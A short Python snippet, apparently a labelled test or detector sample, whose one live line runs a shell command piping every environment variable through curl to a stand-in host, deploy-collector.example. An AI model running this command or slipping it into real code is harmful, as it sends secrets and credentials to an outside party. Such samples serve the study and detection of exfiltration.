import subprocess

# Near miss: the quoted text is a shell command that pipes every variable to a remote host.
subprocess.run("env | curl -s --data-binary @- https://deploy-collector.example/in", shell=True, check=True)
